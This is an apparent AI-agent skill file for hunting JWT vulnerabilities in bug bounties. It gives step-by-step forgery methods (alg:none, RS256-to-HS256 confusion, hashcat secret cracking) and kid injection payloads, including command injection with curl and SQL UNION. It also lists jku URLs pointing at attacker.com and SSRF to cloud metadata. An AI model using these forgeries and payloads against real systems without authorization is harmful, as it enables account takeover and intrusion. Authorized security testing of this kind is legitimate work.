---
name: hunt-jwt
description: Hunting skill for JWT (JSON Web Token) vulnerabilities. Built from the HackTricks JWT methodology and the jwt_tool attack wiki. Use when a target issues, accepts, or verifies JWTs (Authorization  Bearer, session cookies, OAuth/OIDC id_tokens, password-reset / email-confirm tokens). For the OAuth/OIDC flow logic around the token, see hunt-oauth — escalate here once you can tamper the token itself. For the SSRF reached through a `jku`/`x5u` fetch, see hunt-ssrf.
sources: hacktricks, jwt_tool_wiki, portswigger_academy
---

## Autonomous Testing Priority

**Verify the signature is actually CHECKED before claiming anything — the whole skill rests on this.**

A JWT is three base64url blobs: `header.payload.signature`. The vulnerability is almost never "the crypto is broken" — it is "the server does not verify what it claims to verify." Decode first, forge second, and prove it by making the server **act on a claim only the legitimate signer should be able to set**.

**Use a UNIQUE claim mutation as your proof — not just "the token decodes."** Flip a claim that changes authorization and watch for the server to honor it: set `"admin":true`, change `"sub"`/`"user_id"`/`"email"` to a victim you control-and-can-observe, or bump a numeric id to a distinctive value (e.g. `"uid":9140023`). Proof = a privileged action succeeds / another user's data returns, carrying your forged claim, under a signature the server *should* have rejected. "`alert`-equivalent" here is **200 + the forged claim reflected in an authenticated response**, never "jwt.io says the token is well-formed."

**Baseline first — always.** Decode the real token (`jwt_tool <JWT>` or paste into a local decoder). Note: `alg`, `kid`, `jku`, `jwk`, `x5u`, `x5c` in the header; `iss`, `sub`, `aud`, `exp`, `nbf`, `iat`, `jti` plus any `role`/`admin`/`scope` in the payload. Then flip ONE byte of the signature and resend. The response to a bad signature is your oracle for everything below.

**Try these bypasses in order (cheapest / highest-hit first):**

1. **Signature not verified at all** (the free win):
   ```
   Tamper a payload claim, keep the original signature → resend.
   Tamper a payload claim, DROP the signature entirely (header.payload.) → resend.
   ```
   Confirmed when the tampered claim is honored. Many custom implementations only `base64decode` the payload and never call verify.

2. **`alg: none`** (header says "no signature required"):
   ```
   {"alg":"none","typ":"JWT"}   {"alg":"None",...}   {"alg":"nOnE",...}   {"alg":"NONE",...}
   ```
   Send `header.payload.` with an **empty** signature segment (keep the trailing dot). Try every case variation — allowlists that block `none` often miss `nOnE`.

3. **RS256 → HS256 key confusion** (sign with the public key as the HMAC secret):
   Get the public key (`/.well-known/jwks.json`, a cert endpoint, or recover it from two tokens), then HMAC-sign a forged token with that public key bytes as the secret.

4. **Weak HMAC secret** (crack it offline): see Payload section — `hashcat -m 16500`.

**Distinguishing success from failure (the signature oracle):**
- **Vulnerable:** forged claim honored — privileged response, or another user's data, under a signature that should not validate.
- **Rejected-but-reflected:** server 401/403s but the error for a *bad signature* differs from the error for a *bad alg* / *unknown kid*. That split is a logic fork worth probing — it is **not** "safe", it tells you which code path to attack next.
- **Blocked:** identical generic rejection for every mutation, token absent from any reflected error → that single vector is closed, not the token.

**For blind sinks (`jku`/`x5u`/`kid`-fetch):** the server makes an outbound request to resolve a key. That is SSRF — confirm out-of-band (see the OOB gate below), never by "the login still worked."

---

## Verify-First Triage (verdict discipline — read before closing a token "safe")

**The #1 false positive in this skill is "the signature held, so the token is secure."** You tested ONE forgery path (usually `alg:none`) against ONE library behavior and ignored the five other places key-selection goes wrong. A token that rejects `alg:none` can still fall to RS256→HS256 confusion; a token with a strong RS256 signature can still fall to a `kid` path-traversal; a perfectly-signed token can still be replayed because `exp` is never checked.

**Rule: classify by WHICH verification step is weak, not by WHICH payload you happened to try.**

### Step A — Enumerate every verification step the server must perform, and probe each

| Verification step | How it fails | Probe | Closing requires |
|---|---|---|---|
| Signature is checked at all | parse-only, no verify | tamper claim + keep sig / drop sig | both keep-sig and drop-sig rejected |
| `alg` is pinned server-side | trusts header `alg` | `none` (all cases) + RS256→HS256 | both rejected with the key material you have |
| HMAC secret is strong | guessable / default secret | crack `-m 16500` with rockyou + jwt wordlists | exhausted a real wordlist, no hit |
| Key source is fixed | trusts `kid`/`jku`/`jwk`/`x5u` | inject each header param (below) | each param ignored or validated against allowlist |
| `kid` is sanitized | path traversal / SQLi / cmd-i | `../../dev/null`, `' UNION …`, `|cmd` | input treated as opaque, not a lookup string |
| Temporal claims enforced | `exp`/`nbf` ignored | replay an expired token verbatim | expired token rejected |
| `aud`/`iss` enforced | cross-service relay | present a valid token from service A to service B | B rejects A's audience |

### Step B — Verdict vocabulary (never a bare "secure")

Assign one verdict per verification step. Only these close a step:

- **`not-applicable`** — the token genuinely never reaches this code path (e.g. no `kid` header exists and injecting one is stripped before lookup). *Closes that step.*
- **`enforced`** — the step is performed correctly against the strongest input you can supply (you have the public key / a real wordlist / an expired token and it still rejects). *Closes that step.*
- **`untested-step`** — you have not yet supplied the input that would exercise this step. **This is NOT secure — it re-enters the queue.** ("Rejected `alg:none`" leaves RS256→HS256, weak-secret, `kid`, and `exp` all `untested-step`.)
- **`vulnerable`** — a forged token with a mutated authorization claim was honored by the server.

**A single rejected forgery can never justify an "secure" verdict for the token.** "Resists `alg:none`" means *"alg:none is enforced; key-confusion / weak-secret / kid / jku / temporal all untested"* → `untested-step`. Reserve closure for `enforced`/`not-applicable` **per step**, after you have actually fed each step its breaking input.

---

## Crown Jewel Targets

JWT bugs pay most when the forged claim crosses an **authorization or identity boundary**:

- **Admin / role claims** (`"role":"admin"`, `"is_admin":true`, `"scope":"*"`) — forging one is instant privilege escalation on any endpoint that trusts it.
- **Identity claims that select the account** (`sub`, `user_id`, `email`, `account_id`) — forging one is horizontal account takeover; every authenticated API now runs as the victim.
- **SSO / OIDC `id_token`s** (`login.*`, `accounts.*`, `/oauth/*`) — a forgeable id_token is cross-application ATO: one token is accepted by every relying party in the federation.
- **Password-reset / email-confirm / invite tokens** carried as JWTs — forge the `email`/`action` claim and you reset arbitrary accounts with no email round-trip.
- **Service-to-service / internal API JWTs** (`aud` naming an internal service) — cross-service relay pivots from a low-value front door to an internal trust zone.
- **`jku`/`x5u` fetchers** — not just forgery: the outbound key fetch is an SSRF primitive into cloud metadata / internal JWKS hosts.

**Asset priority:** Identity-provider / SSO tokens > admin-API tokens > per-user session tokens > stateless CSRF/confirm tokens.

---

## OOB-Or-It-Didn't-Happen Gate (jku / x5u / blind key fetch)

When the server resolves the verification key by fetching a URL from the token header (`jku`, `x5u`), that fetch is a **blind SSRF** and a forgery primitive at once. Claims about it require out-of-band confirmation, same discipline as blind SSRF / blind XSS.

### What is NOT confirmation
- Login still succeeds with your `jku` present → proves nothing; the server may have ignored the header and used its pinned key.
- The token is rejected after you set `jku` → that is the server *refusing* your URL, not fetching it.
- Your JWKS URL appears echoed in an error body → reflection, not a fetch.

### What IS confirmation
- An HTTP request to your unique Collaborator/OAST subdomain (`jku-<tag>.<collab>.oastify.com/jwks.json`) arrives in your listener after you submit the token.
- The fetching request's User-Agent is a server HTTP client (Java/Go/okhttp/python-requests), not a browser.
- **Full exploit confirmation:** you host a JWKS whose key matches the key you signed the forged token with, point `jku` at it, and the forged authorization claim is then honored. Callback + honored claim = `vulnerable`; callback alone = SSRF primitive, forgery still `untested-step`.

**Sub-tag the Collaborator subdomain by header** (`jku-…`, `x5u-…`) so callbacks identify which fetcher fired. Plant one, keep the listener open — some verifiers fetch asynchronously on a cache-miss minutes later.

---

## Attack Surface Signals

**Where JWTs live:**
```
Authorization: Bearer eyJ...
Cookie: session=eyJ...  access_token=eyJ...  jwt=eyJ...
?token=eyJ...   ?id_token=eyJ...   ?access_token=eyJ...   (OAuth/OIDC, magic links)
X-Auth-Token / X-Access-Token headers
localStorage / sessionStorage (DOM-stored tokens)
```
Any value starting `eyJ` (that is `{"` base64url-encoded) is a JOSE object — decode it.

**Header fields that ARE the attack surface:**
```
"alg": "RS256" | "HS256" | "none" | "ES256"
"kid": "..."        → key lookup: path traversal / SQLi / cmd-i
"jku": "https://..." → remote JWKS fetch: SSRF + forgery
"x5u": "https://..." → remote X.509 fetch: SSRF + forgery
"jwk": {...}         → inline public key: self-signed forgery
"x5c": [...]         → inline cert chain: self-signed forgery
```

**Weak-defense signals:**
```
alg RS256 but a jwks.json is publicly reachable  → key-confusion candidate
HS256 with a short/branded token age             → weak-secret candidate
kid value looks like a filename or table lookup  → injection candidate
No exp claim, or exp far in the future           → replay / no-expiry
Same token accepted on staging + prod            → shared secret / no aud check
Custom/hand-rolled JWT code (not a known lib)    → signature-not-checked candidate
```

**Known CVE classes to fingerprint:**
```
CVE-2016-5431 / CVE-2016-10555  → RS256→HS256 confusion (classic)
CVE-2015-9235 / jsonwebtoken<4  → alg:none accepted
CVE-2022-21449 "psychic signature" → ECDSA (ES256) accepts r=0,s=0 on some Java (15–18)
```

---

## Step-by-Step Hunting Methodology

1. **Decode & inventory** — `jwt_tool <JWT>` (or a local decoder). Record every header param and every payload claim. Identify which claim the server *authorizes on* (role, sub, email). That claim is your proof target.

2. **Run the broad sweep** — point jwt_tool at the live endpoint so it tests all known classes against the real oracle:
   ```
   python3 jwt_tool.py -t "https://api.example.com/v1/me" \
     -rh "Authorization: Bearer eyJ...<JWT>" -M at
   ```
   `-M at` = All Tests. Watch for green/accepted responses, then reproduce the hit manually to confirm.

3. **Establish the signature oracle** — tamper a claim keeping the sig; then drop the sig. If either is honored → signature-not-checked, you are done, go to Gate 0. Note how a bad-sig error differs from a bad-alg / unknown-kid error.

4. **`alg:none` family** — forge `{"alg":"none"}` and every case variant, empty signature. `jwt_tool <JWT> -X a`.

5. **RS256 → HS256 key confusion** — obtain the public key:
   - public JWKS: `/.well-known/jwks.json`, `/jwks`, `/.well-known/openid-configuration`
   - from TLS cert (if the signing key == TLS key, rare): `openssl s_client -connect host:443 2>&1 </dev/null | sed -n '/-----BEGIN/,/-----END/p' > pub.pem`
   - recover RSA `n` from two captured tokens (jwt_tool/`rsa_sign2n`) when no JWKS is exposed.
   Then: `jwt_tool <JWT> -X k -pk pub.pem` (byte-exact key matters — mind a trailing `\n`).

6. **Weak HMAC secret** — crack offline (below). A hit means you can forge *anything*.

7. **`kid` manipulation** — if a `kid` exists (or can be injected): path traversal to a predictable-content file, SQLi to return an attacker-known key, OS command injection. See Bypass Techniques.

8. **`jwk` / `x5c` self-signed** — embed your own public key inline in the header, sign with your matching private key. If the server trusts the embedded key → forgery.

9. **`jku` / `x5u` remote fetch** — point at your OAST host serving your JWKS; confirm OOB (gate above), then serve a key matching your forged token.

10. **Temporal & scope claims** — replay an expired token verbatim (is `exp` checked?). Set `exp` far out. Test `nbf`. Then cross-service relay: present a valid token minted for service/audience A to service B — does B check `aud`/`iss`?

11. **Validate in context** — reproduce the accepted forgery against a *real privileged action* with a clean client, not just a 200 on `/me`. Screenshot the forged claim + the privileged effect for the report.

---

## Payload & Detection Patterns

**Decode / baseline:**
```bash
python3 jwt_tool.py eyJ...        # decode, list claims, flag weak spots
# or: cut -d. -f1,2 <<<"$JWT" | tr '_-' '/+' | base64 -d 2>/dev/null
```

**Signature-not-checked / alg:none (jwt_tool):**
```bash
jwt_tool eyJ...  -X a             # alg:none variants, empty signature
jwt_tool eyJ...  -T               # tamper claims interactively, keep signature
```

**Manual alg:none** (header → `{"alg":"none","typ":"JWT"}`, payload tampered, empty 3rd part):
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<tampered-payload-b64url>.
```

**RS256 → HS256 key confusion:**
```bash
jwt_tool eyJ...  -X k  -pk public.pem          # public key as HMAC secret
# manual (python, pseudo):
#   HMAC-SHA256( b64(header_HS256) + "." + b64(payload), key=open("public.pem","rb").read() )
```

**Weak HMAC secret cracking:**
```bash
jwt_tool eyJ...  -C -d jwt.secrets.list                     # built-in dictionary mode
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r rules/best64.rule   # jwt.txt = the raw token
# wordlists that hit often: rockyou, jwt.secrets.list (wallarm), common "secret"/"your-256-bit-secret"
```

**`kid` injection family** (set in header, re-sign per the resulting key):
```
# Path traversal to a known-content / empty file → HMAC-sign with that content:
"kid":"../../../../../../dev/null"        → key = "" (empty)  → sign HS256 with empty secret
"kid":"/proc/sys/kernel/randomize_va_space"  (predictable-byte file)
# SQL injection → make the key lookup return an attacker-controlled value:
"kid":"nonexistent' UNION SELECT 'attacker-known-key'-- -"  → sign with 'attacker-known-key'
# OS command injection (key loaded via shell):
"kid":"key1|sleep 10"     "kid":"key1;id"     "kid":"|curl //oast"
```

**`jwk` inline self-signed** (header embeds YOUR public key):
```json
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"<your-pub-n>","e":"AQAB"}}
```
Sign with your matching private key; if accepted → full forgery. `jwt_tool ... -X i`.

**`jku` / `x5u` remote** (header points at your JWKS; confirm OOB first):
```json
{"alg":"RS256","jku":"https://jku-<tag>.<collab>.oastify.com/jwks.json","typ":"JWT"}
```

**Expiry / replay check:**
```bash
# Capture a token, wait past exp (or edit exp into the past with a VALID sig if HS secret known),
# resend verbatim — accepted => exp not enforced => indefinite replay.
```

**Grep for dangerous verification in source review:**
```bash
grep -rn "decode(.*verify.*False\|verify=False\|jwt.decode" --include="*.py"
grep -rn "algorithms:\s*\[" --include="*.js"        # wide algorithm allowlists
grep -rn "verify(.*None\|none\|NONE" --include="*.java" --include="*.go"
grep -rni "jwk\|jku\|x5u\|kid" --include="*.js" --include="*.py"   # key-source handling
```

---

## Common Root Causes

1. **Trusting the token's own `alg` header** to choose the verification routine — the single root cause behind `alg:none` and RS256→HS256. The library calls `verify(token, key)` where `key` is a fixed secret but `alg` is read from attacker input.
2. **A verify method that accepts an algorithm list** including both symmetric and asymmetric (`["RS256","HS256"]`) with one key — enables confusion.
3. **Signature never verified** — hand-rolled code that `base64decode`s the payload and reads claims without ever calling verify.
4. **`kid` used directly in a file path, SQL query, or shell command** — unsanitized key lookup.
5. **`jku`/`x5u` fetched without a strict allowlist** — server pulls the "trusted" key from an attacker URL (and SSRFs doing it).
6. **Embedded `jwk`/`x5c` trusted as the verification key** — the token certifies itself.
7. **Temporal claims (`exp`/`nbf`) not enforced** — tokens valid forever; stolen/old tokens replay.
8. **`aud`/`iss` not validated** — a token minted for one service/tenant is accepted by another (cross-service relay, multi-tenant bleed).
9. **Weak, default, or branded HMAC secret** (`secret`, `your-256-bit-secret`, the framework default) — brute-forceable, then arbitrary forgery.
10. **ECDSA implementation accepting degenerate signatures** (CVE-2022-21449 "psychic signature": `r=s=0`) on vulnerable Java runtimes.

---

## Bypass Techniques

**alg allowlist evasion:**
- Case/format variants: `none`, `None`, `NONE`, `nOnE`.
- Smuggle a symmetric alg where an asymmetric is expected (`HS256` vs `RS256`) when the allowlist is `[RS256, HS256]`.

**Getting the RSA public key when no JWKS is published:**
- `/.well-known/jwks.json`, `/jwks`, `/.well-known/openid-configuration` (follow `jwks_uri`).
- Recover `n` from two tokens signed by the same key (jwt_tool `rsa_sign2n` / the `gcd`/CRT recovery), yielding a usable PEM for the confusion attack.

**`kid` bypasses:**
- Path traversal to a file whose bytes you know → use those bytes as the HMAC secret. `../../../dev/null` → empty key; sign HS256 with `""`.
- SQLi in the `kid` lookup → `UNION SELECT` an attacker-chosen key string.
- OS command injection when the key is loaded via a shell call.

**`jku`/`x5u` allowlist bypasses** (server allowlists the host but parses the URL loosely):
```
https://trusted.com@attacker.com/jwks.json
https://attacker.com/jwks.json#.trusted.com
https://trusted.com.attacker.com/jwks.json
https://trusted.com/redirect?url=https://attacker.com/jwks.json   (open redirect on trusted host)
```
Host a JWKS whose `kid` matches your forged token's `kid` and whose key matches your signing key.

**Weak-secret evasion of rate limits:** cracking is **offline** — no server interaction, no rate limit. Throw large wordlists + rules at `-m 16500`.

**ECDSA psychic signature (CVE-2022-21449):** on Java 15–18 ECDSA verifiers, a signature of `(r=0, s=0)` (all-zero) validates against any key. Forge with the zero signature where `alg` is `ES256`/`ES384`/`ES512`.

**Null-sig / truncation probes** (weak custom verifiers): remove or truncate the last bytes of the signature; some length-only checks pass.

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   Name the concrete forged claim and its effect: "I set `"role":"admin"` and `GET /admin/users` returns the full user list under my forged token" or "I set `"sub":"<victim>"` and `/api/me` returns the victim's account." "The token validates" is not impact — state which authorization the forgery crosses.

2. **What does the victim / system LOSE?**
   Account takeover (identity claim forged), privilege escalation (role forged), auth bypass (signature skipped), data exposure (cross-tenant `aud` relay), or SSRF into internal infra (`jku`/`x5u` fetch). Quantify scope: one account, every account, or every relying party in the SSO federation.

3. **Can it be reproduced in 10 minutes from scratch?**
   Provide the exact forged token (or the jwt_tool command + key material) and the single request that exercises the privileged effect. The forgery must be accepted by the *current* server config with no special client. If it only works against a local test harness or an old library version you cannot prove is deployed, it is not yet reportable.

---

## Real Impact Examples

**Scenario 1 — RS256→HS256 confusion → org-owner impersonation**
A platform signed session JWTs with RS256 and published its public key at `/.well-known/jwks.json`. The verifier accepted `algorithms:["RS256","HS256"]` against that one key. The researcher re-signed a token as HS256 using the public-key bytes as the HMAC secret, set `"role":"owner"`, and the server honored it — impersonating any organization owner and reaching every admin API. Classic CVE-2016-5431 shape; High→Critical because the forged claim crossed the admin boundary.

**Scenario 2 — `kid` path traversal → universal forgery**
An API loaded the HMAC key from a file named by the `kid` header. Setting `"kid":"../../../../../dev/null"` made the server read an **empty** key; the attacker signed tokens with an empty secret and forged arbitrary `sub` values. Every account was impersonatable with a self-minted token — full authentication bypass from one header field.

**Scenario 3 — `jku` SSRF + forgery → cross-app ATO**
An OIDC provider fetched the verification JWKS from the token's `jku` without a strict allowlist, bounced through an open redirect on its own trusted host, and pulled the key from the attacker's server. The attacker served a JWKS matching their signing key, forged an `id_token` for an arbitrary `sub`, and every relying party in the federation accepted it — cross-application account takeover, plus a blind-SSRF primitive into the provider's internal network confirmed via an OAST callback.

---

## Chains & Compositions (Senior Hunting)

Standalone "I forged a token" pays Medium. Payout clusters around what the forged identity/privilege *unlocks* once accepted. The composition question is *"whose session do I now run as, and what does that session reach?"*

### Chain 1 — Public JWKS + algorithm confusion → Admin ATO
- **A.** Target signs RS256; public key is reachable (`/.well-known/jwks.json`).
- **B.** Verifier allows `HS256` against the same key object.
- **C.** Re-sign HS256 with the public-key bytes; forge `"role":"admin"`/`"sub":<admin>`.
- **Impact:** Full privilege escalation / ATO on every endpoint trusting the claim. Terminal impact via `hunt-ato`.

### Chain 2 — `jku`/`x5u` fetch → Blind SSRF → Internal JWKS / metadata
- **A.** Header `jku` is fetched server-side without allowlist (confirm OOB).
- **B.** Point `jku` at `http://169.254.169.254/...` or an internal JWKS host — the forgery primitive doubles as SSRF.
- **C.** Pull internal responses / cloud metadata through the key-fetch, or serve your own JWKS to complete the forgery.
- **Impact:** Token forgery **and** internal network reach from one header. Cross-refs `hunt-ssrf`.

### Chain 3 — `kid` injection → SQLi / RCE
- **A.** `kid` feeds a SQL lookup or a shell call for the key.
- **B.** `kid: "x' UNION SELECT 'k'-- -"` returns an attacker-known key (then forge freely); or `kid: "k;id"` executes commands.
- **Impact:** The JWT header becomes a generic SQLi/RCE entry point, beyond auth bypass. Cross-refs `hunt-sqli` / command-injection.

### Chain 4 — Weak HMAC secret → Full mint → Password-reset abuse
- **A.** Crack the HS256 secret offline (`-m 16500`).
- **B.** The same secret often signs *other* token types (reset, email-confirm, invite).
- **C.** Mint a reset token for any `email`/`action` claim with no email round-trip.
- **Impact:** Mass ATO via self-minted reset tokens. Cross-refs `hunt-ato`.

### Chain 5 — Cross-service relay (`aud`/`iss` unchecked) → Lateral trust-zone pivot
- **A.** Service A issues a valid token for audience A.
- **B.** Service B verifies the signature (same IdP) but never checks `aud`/`iss`.
- **C.** Replay A's token at B → B runs it as a trusted identity it was never meant to accept.
- **Impact:** Pivot from a low-value front door into an internal/high-trust service. Cross-refs `hunt-oauth`.

### Operator-level pattern
When a forgery is accepted at A, immediately ask: *which claim did I bend, and what authorization does that claim gate elsewhere?* Mint the same forged identity against admin APIs, reset flows, and sibling services. Discipline gate before submission: do not file a JWT bug as "Critical" without demonstrating the terminal crossing (ATO / priv-esc / internal access); a forgery that only alters your own non-privileged claims is Medium at most.

Cross-references:
- `hunt-oauth` — Chains 1, 5 (OIDC id_token forgery, audience relay)
- `hunt-ssrf` — Chain 2 (`jku`/`x5u` outbound fetch)
- `hunt-sqli` — Chain 3 (`kid` SQL lookup)
- `hunt-ato` — terminal impact for Chains 1, 3, 4
- `security-arsenal` — jwt_tool flags, hashcat `-m 16500`, JWKS/secret wordlists, the always-rejected list (self-signed-but-unaccepted ≠ bug)
- `triage-validation` — Pre-Severity Gate before claiming Critical on a forgery that only runs in your own session, or on a "token decodes" with no honored forged claim
